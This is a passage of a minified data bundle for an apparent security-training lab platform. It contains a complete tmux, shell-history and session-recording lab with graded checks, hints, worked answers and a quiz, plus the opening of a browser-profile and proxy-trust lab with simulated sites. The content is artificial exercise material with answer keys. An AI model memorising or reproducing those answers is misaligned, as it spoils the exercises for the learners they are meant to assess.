`}]},checks:[{id:"new",title:"Start a tmux session with the name `northpier`",type:"simulated_state",condition:"tmux(northpier)",see:{t:"tmux: a terminal that stays",id:"s-tmux-a-terminal-that-stays"},near:[{k:"if",cond:"tmux(0)",html:"A session without a name is called 0. Rename it: <code>tmux rename-session northpier</code>."},{k:"cmd",re:"^tmux new northpier",fl:"",html:"Without <code>-s</code>, tmux takes the word for a command that it should run. Write <code>tmux new -s northpier</code>."}],hints:["The command is <code>tmux new</code>, and <code>-s</code> gives the session a name.","<code>tmux new -s northpier</code>"],learnHtml:"A session is a workplace with a name. One for each client is a good rule, because then you never type a command for one of them into the window of another.",answer:{cmds:["tmux new -s northpier"]},titleHtml:"Start a tmux session with the name <code>northpier</code>"},{id:"split",title:"Split the window into two panes side by side",detail:"Press `Ctrl+b`, let go, then `%`. Or type `tmux split-window -h`.",type:"simulated_state",condition:"tmuxLike(northpier, /panes=[2-9] dir=h/)",see:{t:"The keys",id:"s-the-keys"},near:[{k:"if",cond:"tmuxLike(northpier, /panes=2 dir=v/)",html:"Now they are above each other. That was the quotation mark, or <code>-v</code>. Close one with <code>exit</code>, and use <code>%</code> or <code>-h</code>."},{k:"if",cond:"!tmux(northpier)",html:"The session is gone. Start it again: <code>tmux new -s northpier</code>."}],hints:["On most keyboards, <code>%</code> needs the Shift key. In the green line you can see when tmux is waiting for the second key.","The same as a command: <code>tmux split-window -h</code>. The h stands for horizontal, so the panes stand side by side.","<code>tmux split-window -h</code>"],learnHtml:"Two shells next to each other: on the left the job, on the right your questions. Press <code>Ctrl+b</code>, <strong>let go</strong>, and then <code>%</code>.",answer:{cmds:["tmux split-window -h"]},titleHtml:"Split the window into two panes side by side",detailHtml:"Press <code>Ctrl+b</code>, let go, then <code>%</code>. Or type <code>tmux split-window -h</code>."},{id:"window",title:"Open a second window with the name `notes`",detail:"`Ctrl+b`, then `c`. The name: `Ctrl+b`, then a comma.",type:"simulated_state",condition:"tmuxLike(northpier, /notes panes/)",see:{t:"The keys",id:"s-the-keys"},near:[{k:"if",cond:"tmuxLike(northpier, /1:bash/)",html:"The window is there. Now the name: <code>Ctrl+b</code> and then a comma, or <code>tmux rename-window notes</code>."}],hints:["<code>Ctrl+b</code> and then <code>c</code> makes a new one. <code>Ctrl+b</code> and then a comma changes its name.","As one command: <code>tmux new-window</code> with the option <code>-n</code>.","<code>tmux new-window -n notes</code>"],learnHtml:"A <strong>window</strong> in tmux is like a tab. The line at the bottom shows them all, and a star marks the one that you see.",answer:{cmds:["tmux new-window -n notes"]},titleHtml:"Open a second window with the name <code>notes</code>",detailHtml:"<code>Ctrl+b</code>, then <code>c</code>. The name: <code>Ctrl+b</code>, then a comma."},{id:"job",title:"Start `./probe.sh` in one pane, and leave the session with `Ctrl+b d` while it is working",type:"simulated_state",condition:"exists(/home/learner/northpier/probe-done.txt) && tmux.detached == northpier",see:{t:"tmux: a terminal that stays",id:"s-tmux-a-terminal-that-stays"},near:[{k:"if",cond:"tmux.detached == northpier && !exists(/home/learner/northpier/probe-done.txt)",html:"You are out, and the job is still working. Wait a few seconds."},{k:"if",cond:"exists(/home/learner/northpier/probe-done.txt) && !tmux.detached",html:"The job has finished already. No problem: now leave the session with <code>Ctrl+b d</code>."},{k:"cmd",re:"^exit",fl:"",html:"<code>exit</code> ends the shell and closes the pane. To leave and let everything go on, use <code>Ctrl+b d</code>."}],hints:["Start <code>./probe.sh</code>. If you like, go back to the first window before, with <code>Ctrl+b 0</code>.","While it is counting, press <code>Ctrl+b</code>, let go, and press <code>d</code> for detach. The job goes on without you.","You need about five seconds of patience. Without keys: open another pane and type <code>tmux detach</code> there."],learnHtml:"Now the reason why everybody uses tmux. Start something that takes time, and go away.",answer:{cmds:["./probe.sh","tmux detach"]},titleHtml:"Start <code>./probe.sh</code> in one pane, and leave the session with <code>Ctrl+b d</code> while it is working"},{id:"list",title:"You are outside now. List the sessions. How many windows does `northpier` have?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"tmux: a terminal that stays",id:"s-tmux-a-terminal-that-stays"},near:[{k:"ans",v:"1",html:"That is the number of sessions, or you have closed a window. Look at the line of northpier."},{k:"ans",v:"3",html:"Panes are not windows. The number stands behind the name of the session."}],hints:["<code>tmux ls</code> lists all sessions, with the number of windows.","If you followed the tasks, there is one with the shells and one called notes.","It says <strong>2</strong> windows."],learnHtml:"You see the normal prompt again. The session still exists, only nobody looks at it.",answer:{v:"2"},titleHtml:"You are outside now. List the sessions. How many windows does <code>northpier</code> have?"},{id:"back",title:"Go back into the session. Is your job still there?",type:"simulated_state",condition:"tmux.detached == northpier && looked(northpier) && tmuxscreenLike(northpier, /finished, 3 of 12/)",see:{t:"tmux: a terminal that stays",id:"s-tmux-a-terminal-that-stays"},near:[{k:"cmd",re:"^tmux new",fl:"",html:"<code>new</code> makes a second workplace. You want to go back into the old one: <code>tmux attach -t northpier</code>."},{k:"if",cond:"looked(northpier) && !tmuxscreenLike(northpier, /finished, 3 of 12/)",html:"You are back, but the job has not run to its end in this session. Start <code>./probe.sh</code> once more."}],hints:["The opposite of detach is attach. <code>-t</code> names the target.","<code>tmux attach -t northpier</code>"],learnHtml:"In real life, there would be a night, or a train journey, between leaving and coming back. You could even come from another computer, with ssh.",answer:{cmds:["tmux attach -t northpier"]},titleHtml:"Go back into the session. Is your job still there?"},{id:"scroll",title:"Scroll back in the pane with the job: open the copy mode with `Ctrl+b [`, use the arrow or page keys, and leave it with `q`",type:"simulated_state",condition:"tmux.copy",see:{t:"The keys",id:"s-the-keys"},near:[],hints:["<code>Ctrl+b</code>, let go, then <code>[</code>. A small counter appears in the upper right corner.","Move with Page Up, Page Down or the arrow keys.","Leave it with <code>q</code>. If your terminal does not react to typing, you are probably still in copy mode."],learnHtml:"Long output runs out of the top of the pane. In <strong>copy mode</strong>, the keys no longer write into the shell. They move the view.",answer:{steps:["Leave it with <code>q</code>.","If your terminal does not react to typing, you are probably still in copy mode."]},titleHtml:"Scroll back in the pane with the job: open the copy mode with <code>Ctrl+b [</code>, use the arrow or page keys, and leave it with <code>q</code>"},{id:"conf",title:"Write a file `~/.tmux.conf`: the mouse on, and 50000 lines of memory for each pane. Then let tmux read it",type:"simulated_state",condition:"has(/home/learner/.tmux.conf, /^\\s*set(-option)?\\s+-g\\s+mouse\\s+on/m) && tmuxoptLike(mouse, /^on$/) && tmuxoptLike(history-limit, /^50000$/)",see:{t:"Your own settings",id:"s-your-own-settings"},near:[{k:"if",cond:"exists(/home/learner/.tmux.conf) && tmuxoptLike(history-limit, /^2000$/)",html:"The file is there, but tmux has not read it yet, or the line has a mistake. <code>tmux source-file ~/.tmux.conf</code> tells you."},{k:"if",cond:"exists(/home/learner/northpier/.tmux.conf)",html:"The file belongs into your home folder: <code>~/.tmux.conf</code>."},{k:"if",cond:"tmuxoptLike(mouse, /on/) && !has(/home/learner/.tmux.conf, /mouse/)",html:"That counts for today only. Write it into <code>~/.tmux.conf</code>."}],hints:["Write two lines into <code>~/.tmux.conf</code>: <code>set -g mouse on</code> and <code>set -g history-limit 50000</code>.","The command for reading it again is <code>tmux source-file ~/.tmux.conf</code>.","<code>printf &#39;set -g mouse on\\nset -g history-limit 50000\\n&#39; &gt; ~/.tmux.conf</code>, then <code>tmux source-file ~/.tmux.conf</code>"],learnHtml:"Two settings that nearly everybody wants. tmux reads the file when it starts, and yours is running already, so tell it.",answer:{cmds:["printf 'set -g mouse on\\nset -g history-limit 50000\\n' > ~/.tmux.conf","tmux source-file ~/.tmux.conf"]},titleHtml:"Write a file <code>~/.tmux.conf</code>: the mouse on, and 50000 lines of memory for each pane. Then let tmux read it"},{id:"pipe",title:"Let tmux write everything from this pane into `~/northpier/logs/pane.log`. Then run `keel -host 198.51.100.80`",type:"simulated_state",condition:"has(/home/learner/northpier/logs/pane.log, /443\\/tcp/)",see:{t:"pipe-pane",id:"s-pipe-pane"},near:[{k:"if",cond:"exists(/home/learner/northpier/logs/pane.log)",html:"The file exists. Now run <code>keel -host 198.51.100.80</code> in this pane. If you typed the pipe-pane command twice, it is switched off again."},{k:"cmd",re:"pipe-pane.*'cat > ",fl:"",html:"One arrow would replace the old log every time. Use two, <code>&gt;&gt;</code>."}],hints:["The command is <code>tmux pipe-pane -o</code>, and then, in quotation marks, where the text shall go.","<code>tmux pipe-pane -o &#39;cat &gt;&gt; ~/northpier/logs/pane.log&#39;</code>","Then <code>keel -host 198.51.100.80</code> in the same pane."],learnHtml:"From this moment, the pane has a witness: what appears on the screen also goes into a file. Do that at the beginning of a test, not when somebody asks.",answer:{cmds:["tmux pipe-pane -o 'cat >> ~/northpier/logs/pane.log'","keel -host 198.51.100.80"]},titleHtml:"Let tmux write everything from this pane into <code>~/northpier/logs/pane.log</code>. Then run <code>keel -host 198.51.100.80</code>"},{id:"when",title:"The client asks when Simon has scanned `198.51.100.81`. His history is in `simon_history`, with the time as a number above each command. What time was it, in UTC?",type:"answer_submitted",prompt:"Hours and minutes",accept:["14:09","14:09:58","14:09 UTC","2.09 pm","2:09 pm"],see:{t:"A history with a clock",id:"s-a-history-with-a-clock"},near:[{k:"ans",v:"14:10",html:"Nearly. It began two seconds earlier, at 14:09:58. Write 14:09."},{k:"ans",v:"13:10",html:"That was the first computer, .80. The question is about .81."},{k:"ans",v:"14:55",html:"That is the number of the next command. It stands above the command that it belongs to."},{k:"cmd",re:"^date -d @",fl:"",html:"That shows your own time zone. Add <code>-u</code> for UTC, then it is right everywhere."}],hints:["<code>cat simon_history</code>, and find the command with 198.51.100.81. The number stands above it.","<code>date</code> translates it. <code>-u</code> means UTC, and <code>-d @NUMBER</code> gives the time.","<code>date -u -d @1794924598</code> prints 14:09:58, so <strong>14:09</strong>."],learnHtml:"Because Simon had set the time format, his history has a number above every command: <strong>Unix time</strong>, the seconds since 1970, in UTC.",answer:{v:"14:09"},titleHtml:"The client asks when Simon has scanned <code>198.51.100.81</code>. His history is in <code>simon_history</code>, with the time as a number above each command. What time was it, in UTC?"},{id:"times",title:"Give your own history date and time: set `HISTTIMEFORMAT` in `~/.bashrc`, read the file again, and look at `history`",type:"simulated_state",condition:"history-times && has(/home/learner/.bashrc, /^[^#]*HISTTIMEFORMAT=/m)",see:{t:"A history with a clock",id:"s-a-history-with-a-clock"},near:[{k:"if",cond:"history-times && !has(/home/learner/.bashrc, /HISTTIMEFORMAT/)",html:"It works here, until you close this terminal. Write it into <code>~/.bashrc</code>, too."},{k:"if",cond:"has(/home/learner/.bashrc, /HISTTIMEFORMAT/)",html:"The line is in the file. Now <code>source ~/.bashrc</code>, and look at <code>history</code>."}],hints:["The line is <code>export HISTTIMEFORMAT=&#39;%F %T &#39;</code>, with a space before the last quotation mark.","Add it to <code>~/.bashrc</code> with <code>&gt;&gt;</code>, and read the file with <code>source ~/.bashrc</code>.","<code>echo &quot;export HISTTIMEFORMAT=&#39;%F %T &#39;&quot; &gt;&gt; ~/.bashrc</code>, then <code>source ~/.bashrc</code>, then <code>history</code>"],learnHtml:"Now you. Without this line, your history knows what you did, but not when, and half of its value is gone.",answer:{cmds:[`echo "export HISTTIMEFORMAT='%F %T '" >> ~/.bashrc`,"source ~/.bashrc","history 5"]},titleHtml:"Give your own history date and time: set <code>HISTTIMEFORMAT</code> in <code>~/.bashrc</code>, read the file again, and look at <code>history</code>"},{id:"secret",title:"A password in a command would now be stored for years. Set `HISTCONTROL=ignorespace` and run a command that begins with a **space**, so that it is not kept",type:"simulated_state",condition:"hist-skipped",see:{t:"Secrets do not belong into a command line",id:"s-secrets-do-not-belong-into-a-command-line"},near:[{k:"cmd",re:"^echo|^keel|^ls",fl:"",html:"There was no space at the beginning, so it is in the history."}],hints:["Type <code>HISTCONTROL=ignorespace</code> first.","Then a command with a space <strong>in front</strong> of it. Look at the end of <code>history</code>: it is missing.","<code>HISTCONTROL=ignorespace</code>, then <code> echo secret</code> with a space at the beginning"],learnHtml:"The best way is not to have a password in a command at all. For the rare case that there is no other way, this setting helps.",answer:{cmds:["HISTCONTROL=ignorespace"," echo secret"]},titleHtml:"A password in a command would now be stored for years. Set <code>HISTCONTROL=ignorespace</code> and run a command that begins with a <strong>space</strong>, so that it is not kept"},{id:"rec",title:"Record a session: start `script` with the log file `logs/day1.log` and a timing file `logs/day1.tm`, run `keel -host 198.51.100.81`, and leave with `exit`",type:"simulated_state",condition:"has(/home/learner/northpier/logs/day1.log, /keel -host 198\\.51\\.100\\.81[\\s\\S]*443\\/tcp[\\s\\S]*Script done on/) && has(/home/learner/northpier/logs/day1.tm, /^\\d/)",see:{t:"script",id:"s-script"},near:[{k:"if",cond:"exists(/home/learner/northpier/logs/day1.log) && !has(/home/learner/northpier/logs/day1.log, /Script done on/)",html:"The recording is still running. Do what you want to show, and end it with <code>exit</code>."},{k:"if",cond:"has(/home/learner/northpier/logs/day1.log, /Script done on/) && !exists(/home/learner/northpier/logs/day1.tm)",html:"There is a log, but no timing. Record it once more, with <code>-T logs/day1.tm</code>."},{k:"if",cond:"has(/home/learner/northpier/logs/day1.log, /Script done on/) && !has(/home/learner/northpier/logs/day1.log, /443\\/tcp/)",html:"The recording has ended without the scan. Record it again, and run <code>keel -host 198.51.100.81</code> before <code>exit</code>."}],hints:["<code>script</code> takes the name of the log. <code>-T</code> names the file for the timing.","In the new shell, type <code>keel -host 198.51.100.81</code>, and then <code>exit</code>. It says &quot;Script done.&quot;","<code>script -T logs/day1.tm logs/day1.log</code>, then <code>keel -host 198.51.100.81</code>, then <code>exit</code>"],learnHtml:"<code>script</code> opens a new shell and records it. Everything between the first line and <code>exit</code> goes into the log, with the time at both ends.",answer:{cmds:["script -T logs/day1.tm logs/day1.log","keel -host 198.51.100.81","exit"]},titleHtml:"Record a session: start <code>script</code> with the log file <code>logs/day1.log</code> and a timing file <code>logs/day1.tm</code>, run <code>keel -host 198.51.100.81</code>, and leave with <code>exit</code>"},{id:"play",title:"Play the recording back with `scriptreplay`",type:"simulated_state",condition:"replayed",see:{t:"script",id:"s-script"},near:[{k:"cmd",re:"^scriptreplay [^-]",fl:"",html:"Give the timing file with <code>-T</code>, then the log: <code>scriptreplay -T logs/day1.tm logs/day1.log</code>."}],hints:["<code>scriptreplay</code> needs both files: first the timing after <code>-T</code>, then the log.","A number at the end makes it faster.","<code>scriptreplay -T logs/day1.tm logs/day1.log 5</code>"],learnHtml:"A log is good for searching. A replay shows what somebody saw, in the same order and with the same pauses.",answer:{cmds:["scriptreplay -T logs/day1.tm logs/day1.log 5"]},titleHtml:"Play the recording back with <code>scriptreplay</code>"}],flags:[],quiz:[{id:"q1",prompt:"Your connection to a server breaks while a scan is running in tmux. What happens to the scan?",options:["It goes on, and you find it with `tmux attach`","It stops at once","It waits until you are back","It starts again from the beginning, when you sign in"],correct:0,explanation:"The programs belong to the tmux server on that computer, not to your connection. Without tmux, the shell and everything in it would be ended.",promptHtml:"Your connection to a server breaks while a scan is running in tmux. What happens to the scan?",optionsHtml:["It goes on, and you find it with <code>tmux attach</code>","It stops at once","It waits until you are back","It starts again from the beginning, when you sign in"],explHtml:"The programs belong to the tmux server on that computer, not to your connection. Without tmux, the shell and everything in it would be ended."},{id:"q2",prompt:"Which keys split a window into left and right?",options:["`Ctrl+b` and then `%`","`Ctrl+%`",'`Ctrl+b` and then `"`',"`Ctrl+b` and then `s`"],correct:0,explanation:"The percent sign has a line in the middle, which helps to remember it. The quotation mark splits into top and bottom.",promptHtml:"Which keys split a window into left and right?",optionsHtml:["<code>Ctrl+b</code> and then <code>%</code>","<code>Ctrl+%</code>","<code>Ctrl+b</code> and then <code>&quot;</code>","<code>Ctrl+b</code> and then <code>s</code>"],explHtml:"The percent sign has a line in the middle, which helps to remember it. The quotation mark splits into top and bottom."},{id:"q3",prompt:"Why does a log of a test need the time zone, or better UTC?",options:["Because tmux can only write UTC","The client compares it with his own logs, and needs the same clock","Because a report with local times is not accepted by any court or client"],correct:1,explanation:"Systems in different countries, and summer time, make local times ambiguous. Agree on one clock, and write it down: 14:10 UTC.",promptHtml:"Why does a log of a test need the time zone, or better UTC?",optionsHtml:["Because tmux can only write UTC","The client compares it with his own logs, and needs the same clock","Because a report with local times is not accepted by any court or client"],explHtml:"Systems in different countries, and summer time, make local times ambiguous. Agree on one clock, and write it down: 14:10 UTC."},{id:"q4",prompt:"What is in a file that `script` has written?",options:["Commands and everything the programs printed, in the order of the terminal","A video of the screen, which every player for films can show again","Only the commands that you typed"],correct:0,explanation:"With a timing file you can even play it again at the original speed. It also contains secrets that were printed, so treat it as data of the client.",promptHtml:"What is in a file that <code>script</code> has written?",optionsHtml:["Commands and everything the programs printed, in the order of the terminal","A video of the screen, which every player for films can show again","Only the commands that you typed"],explHtml:"With a timing file you can even play it again at the original speed. It also contains secrets that were printed, so treat it as data of the client."},{id:"q5",prompt:"Which way of giving a password to a program is the worst?",options:["Writing it into the command line","Typing it when the program asks","Reading it from a password manager"],correct:0,explanation:"It stands in the history, in your log, and for a moment in the list of processes, where other users of the computer can read it.",promptHtml:"Which way of giving a password to a program is the worst?",optionsHtml:["Writing it into the command line","Typing it when the program asks","Reading it from a password manager"],explHtml:"It stands in the history, in your log, and for a moment in the list of processes, where other users of the computer can read it."}],groups:[{title:"A workplace with panes",checks:["new","split","window","job","list","back","scroll","conf"]},{title:"What did we do, and when?",checks:["pipe","when","times","secret"]},{title:"A recording",checks:["rec","play"]}],walk:`<ol>
<li><code>tmux new -s northpier</code>.</li>
<li><code>Ctrl+b %</code>.</li>
<li><code>Ctrl+b c</code>, then <code>Ctrl+b ,</code> and the name.</li>
<li><code>./probe.sh</code>, then <code>Ctrl+b d</code>.</li>
<li><code>tmux ls</code>.</li>
<li><code>tmux attach -t northpier</code>.</li>
<li><code>Ctrl+b [</code>, Page Up, <code>q</code>.</li>
<li>Write <code>~/.tmux.conf</code>, and <code>tmux source-file ~/.tmux.conf</code>.</li>
<li><code>tmux pipe-pane</code>, then <code>keel</code>.</li>
<li>Find the number above the command, and give it to <code>date</code>.</li>
<li><code>HISTTIMEFORMAT</code> in <code>~/.bashrc</code>.</li>
<li><code>HISTCONTROL=ignorespace</code>, and a command with a space in front.</li>
<li><code>script -T</code>, <code>keel</code>, <code>exit</code>.</li>
<li><code>scriptreplay</code>.</li>
</ol>
`,lessonHtml:`<p>You will spend more time in the terminal than in any other window. With three tools it becomes a workplace: <strong>tmux</strong> keeps your work alive and shows several things at once, the <strong>history</strong> remembers what you typed and when, and <strong>script</strong> records the rest. Together they answer the question that every client asks some day: what exactly did you do at ten past two?</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to work with sessions, windows and panes in tmux</li>
<li>How to leave a running job and come back to it</li>
<li>How to give your history a clock, and how to keep passwords out of it</li>
<li>How to record a session, and play it again</li>
</ul>
<h2 id="s-tmux-a-terminal-that-stays">tmux: a terminal that stays</h2>
<p>Normally, programs belong to the terminal in which you started them. Close it, or lose the connection to a server, and they are gone. <code>tmux</code> puts itself in between: the programs run in a <strong>session</strong> that lives on that computer, and your terminal only looks at it.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>What it is</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Session</strong></td>
<td>a workplace with a name, for example one for each client</td>
</tr>
<tr>
<td><strong>Window</strong></td>
<td>like a tab. It fills the whole terminal</td>
</tr>
<tr>
<td><strong>Pane</strong></td>
<td>a part of a window. Two shells side by side</td>
</tr>
<tr>
<td><strong>Detach</strong></td>
<td>leave the session. Everything in it goes on</td>
</tr>
<tr>
<td><strong>Attach</strong></td>
<td>look at it again, also from another computer</td>
</tr>
</tbody></table></div>
<pre><code class="language-bash">tmux new -s northpier       # start, with a name
tmux ls                     # which sessions are there?
tmux attach -t northpier    # go back
tmux kill-session -t northpier
</code></pre>
<p>The green line at the bottom shows the name of the session, the windows, and the clock.</p>
<h3 id="s-the-keys">The keys</h3>
<p>Every key of tmux begins with the <strong>prefix</strong>: press <code>Ctrl+b</code>, let go, then press one more key.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Key after <code>Ctrl+b</code></th>
<th>What it does</th>
</tr>
</thead>
<tbody><tr>
<td><code>%</code></td>
<td>split into left and right</td>
</tr>
<tr>
<td><code>&quot;</code></td>
<td>split into top and bottom</td>
</tr>
<tr>
<td>arrow keys</td>
<td>go to the pane in this direction</td>
</tr>
<tr>
<td><code>z</code></td>
<td>make this pane big, and small again</td>
</tr>
<tr>
<td><code>x</code></td>
<td>close this pane</td>
</tr>
<tr>
<td><code>c</code></td>
<td>new window</td>
</tr>
<tr>
<td><code>,</code></td>
<td>give the window a name</td>
</tr>
<tr>
<td><code>n</code>, <code>p</code>, <code>0</code> to <code>9</code></td>
<td>next, previous, this window</td>
</tr>
<tr>
<td><code>d</code></td>
<td>detach</td>
</tr>
<tr>
<td><code>[</code></td>
<td>scroll back (copy mode). <code>q</code> leaves it</td>
</tr>
<tr>
<td><code>?</code></td>
<td>list of all keys</td>
</tr>
</tbody></table></div>
<p>All of it also exists as a command: <code>tmux split-window -h</code>, <code>tmux new-window -n notes</code>, <code>tmux detach</code>. On a phone or tablet, this lab shows a button for <code>Ctrl+b</code> under the terminal.</p>
<p>Copy mode: with the arrow keys and Page Up you walk through the old output. <code>Ctrl+r</code> searches backwards.</p>
<h3 id="s-your-own-settings">Your own settings</h3>
<p><code>~/.tmux.conf</code> is read when the tmux server starts:</p>
<pre><code>set -g mouse on
set -g history-limit 50000
</code></pre>
<p>With the mouse on, you can click into panes and scroll with the wheel. The second line lets each pane remember 50000 lines instead of 2000. If tmux is running already, tell it: <code>tmux source-file ~/.tmux.conf</code>. For panes that are open already, the new limit does not count.</p>
<h2 id="s-a-log-of-everything">A log of everything</h2>
<p>A tester writes down what he does, and lets the computer do most of the writing.</p>
<h3 id="s-pipe-pane">pipe-pane</h3>
<pre><code class="language-bash">tmux pipe-pane -o &#39;cat &gt;&gt; ~/northpier/logs/pane.log&#39;
</code></pre>
<p>From now on, everything that appears in this pane also goes into the file. The same command once more ends it.</p>
<h3 id="s-script">script</h3>
<p><code>script</code> starts a new shell and records it until you type <code>exit</code>:</p>
<pre><code class="language-bash">script -T logs/day1.tm logs/day1.log
...
exit
scriptreplay -T logs/day1.tm logs/day1.log 5
</code></pre>
<p>The log has a first and a last line with date and time zone. With the timing file (<code>-T</code>), <code>scriptreplay</code> shows the session again, here five times faster. That is good for training, and for the question &quot;what did you see at that moment?&quot;</p>
<p>Both files contain <strong>everything that was printed</strong>: also passwords and data of the client. So they belong into the encrypted folder of this client, and they are deleted with it. See lab 11.</p>
<h2 id="s-a-history-with-a-clock">A history with a clock</h2>
<p>Bash remembers your commands in <code>~/.bash_history</code>, but not when. One line changes that:</p>
<pre><code class="language-bash">export HISTTIMEFORMAT=&#39;%F %T &#39;
</code></pre>
<p><code>%F</code> is the date, <code>%T</code> the time. <code>history</code> now prints them, and in the file, a line with a number stands above each command. That number is <strong>Unix time</strong>: the seconds since 1 January 1970, in UTC. <code>date</code> translates it:</p>
<pre><code class="language-bash">date -u -d @1794921002
</code></pre>
<p>Commands that ran before you set the variable have no time of their own.</p>
<p>Other useful settings for <code>~/.bashrc</code>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Line</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>HISTSIZE=100000</code>, <code>HISTFILESIZE=200000</code></td>
<td>remember more</td>
</tr>
<tr>
<td><code>HISTCONTROL=ignorespace</code></td>
<td>do not store commands that begin with a space</td>
</tr>
<tr>
<td><code>PROMPT_COMMAND=&#39;history -a&#39;</code></td>
<td>write each command to the file at once, not only at the end</td>
</tr>
</tbody></table></div>
<h3 id="s-secrets-do-not-belong-into-a-command-line">Secrets do not belong into a command line</h3>
<p><code>mysql -pSummer2026</code> stands in the history, in the log, and for a moment in the list of processes, which other users can read. Better: let the program ask, or take the password from a manager, as in lab 10. If there is no other way, a space in front and <code>HISTCONTROL=ignorespace</code> keep it at least out of the history. Log files still have it.</p>
<h2 id="s-one-clock">One clock</h2>
<p>Agree on one time zone with the client before the test, best <strong>UTC</strong>, and write it into every log. <code>date -u</code> shows it. A log in Bristol and a server in Berlin differ by one hour all year, because both change their clocks in the same night. A server in New York is five hours behind Bristol, but only four hours for about three weeks in March and one week at the end of October, because the United States changes on other days.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://github.com/tmux/tmux/wiki/Getting-Started" target="_blank" rel="noopener noreferrer">tmux, Getting Started</a></li>
<li><a href="https://www.gnu.org/software/bash/manual/html_node/Bash-History-Facilities.html" target="_blank" rel="noopener noreferrer">GNU Bash manual: Bash History Facilities</a></li>
<li><a href="https://man7.org/linux/man-pages/man1/script.1.html" target="_blank" rel="noopener noreferrer">script(1)</a> and <a href="https://man7.org/linux/man-pages/man1/scriptreplay.1.html" target="_blank" rel="noopener noreferrer">scriptreplay(1)</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"07-browser",title:"A browser for testing",summary:"Separate your private life from the client with profiles, put a proxy in between, trust its certificate only where you must, and choose extensions with care.",track:"core",difficulty:"intermediate",estimated_minutes:45,tags:["browser","profiles","proxy","certificates","extensions","privacy"],objectives:["Use one browser profile for each client","Send the traffic of one profile through a proxy","Explain what it means to trust the authority of a proxy","Judge an extension by its permissions"],standards:{mitre_attack:["T1176","T1553.004","T1539"],owasp:["A07:2021"],cis:["Control 9"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["web","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner",apps:["profiles","tide","sluice","terminal","files","guide"],open:["profiles"],banner:!1,notify:{title:"From Helen Carter",body:"In the last report there was a screenshot with the private mail of Simon in the next tab. Never again. Please set up a browser profile for Northpier, and check what the old profile still trusts.",icon:"profiles"},web:{ca:{"/home/learner/sluice-ca.crt":"sluice"},start:"https://stage.northpier.example/",links:[["Northpier, test system","https://stage.northpier.example/"]],sites:[{host:"stage.northpier.example",ip:"198.51.100.80",tls:!0,routes:[{path:"/",headers:{"X-Powered-By":"Quayside 2.1.4","Set-Cookie":"np_visit=7f3a; Path=/; Secure"},body:'<!doctype html><html><head><title>Northpier Ferries (test)</title><script src="https://stats.other-firm.example/count.js"><\/script></head><body style="font-family:sans-serif;margin:2rem"><h1>Northpier Ferries</h1><p>Test system. Bookings made here are not real.</p><p><a href="/times">Departure times</a></p></body></html>'},{path:"/times",body:'<!doctype html><html><head><title>Times</title></head><body style="font-family:sans-serif;margin:2rem"><h1>Departure times</h1><ul><li>08:10 Isle of Marrow</li><li>12:40 Isle of Marrow</li></ul><p><a href="/">Back</a></p></body></html>'},{path:"/robots.txt",headers:{"Content-Type":"text/plain"},body:`User-agent: *
Disallow: /office/
`}]},{host:"stats.other-firm.example",ip:"203.0.113.140",tls:!0,routes:[{path:"/count.js",headers:{"Content-Type":"text/javascript"},body:`/* counts visitors */
`}]}]},toolbox:{browser:{profiles:[{name:"default",default:!0,addons:["coupon","blocker"],trust:["Sluice Interception CA"],cookies:[{name:"mail_sid",value:"a81f",domain:"mail.saltmarsh.example"},{name:"bank_id",value:"c02e",domain:"www.harbour-bank.example"},{name:"shop",value:"9d1",domain:"shop.tea-and-books.example"},{name:"np_admin",value:"55ab",domain:"www.northpier.example"}]}],addons:[{id:"headers",name:"Header Lamp",by:"Harbour Tools",users:"41,000",date:"October 2026",about:"Shows the answer headers of the page that you are looking at, when you click on it.",perms:["Access the page in the current tab, only when you click the button"]},{id:"blocker",name:"Quiet Pages",by:"Quiet Pages project",users:"2,100,000",date:"November 2026",about:"Blocks advertising and trackers. Open source, checked by the store of the browser.",perms:["Block content on any page","Access your data for all websites"]},{id:"helper",name:"Pentest Helper ALL IN ONE",by:"qx81",users:"312",date:"last Saturday",about:"Every tool in one button!!! Payloads, cookies, passwords. Free forever.",perms:["Access your data for all websites","Read and change the clipboard","Read all cookies","Exchange messages with programs other than the browser"]},{id:"coupon",name:"Coupon Finder",by:"Bargain Media Ltd",users:"900,000",date:"2024, sold to a new owner in 2025",about:"Finds discounts while you shop.",perms:["Access your data for all websites","Read your browsing history","Send data to the maker"]}]}}},checks:[{id:"count",title:"Look at the profile `default` in **Tidebrowser Profiles**. How many cookies does it carry around?",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Profiles: a room for each client",id:"s-profiles-a-room-for-each-client"},near:[{k:"ans",v:"0",html:"Look at the profile <code>default</code>, not at a new one."}],hints:["Open <strong>Tidebrowser Profiles</strong>. On the left stands the profile <code>default</code>.","The tab General shows a line with the cookies and the sites they belong to.","There are <strong>4</strong>: mail, bank, a shop, and one of the client."],learnHtml:"Before you build something new, look at what you carry with you. Every cookie is an open session somewhere, and each of them could get into a test or a screenshot.",answer:{v:"4"},titleHtml:"Look at the profile <code>default</code> in <strong>Tidebrowser Profiles</strong>. How many cookies does it carry around?"},{id:"new",title:"Create a profile with the name `northpier`, and launch it in the browser",type:"simulated_state",condition:"profile(northpier) && profile.on == northpier",see:{t:"Profiles: a room for each client",id:"s-profiles-a-room-for-each-client"},near:[{k:"if",cond:"profile(northpier) && !(profile.on == northpier)",html:"It exists. Now launch it."}],hints:["The button on the left creates a profile. Give it the name <code>northpier</code>, in small letters.","Creating is not yet using. The button &quot;Launch profile in the browser&quot; switches to it.","Create, type <code>northpier</code>, press Create, then press <strong>Launch profile in the browser</strong>."],learnHtml:"A new profile is an empty browser. It knows nothing about you, and the client gets nothing to see.",answer:{steps:["Create, type <code>northpier</code>, press Create, then press <strong>Launch profile in the browser</strong>."]},titleHtml:"Create a profile with the name <code>northpier</code>, and launch it in the browser"},{id:"calm",title:"Switch off for `northpier`: saving passwords, and sending technical data to the maker of the browser",type:"simulated_state",condition:"profileLike(northpier, /passwords=off 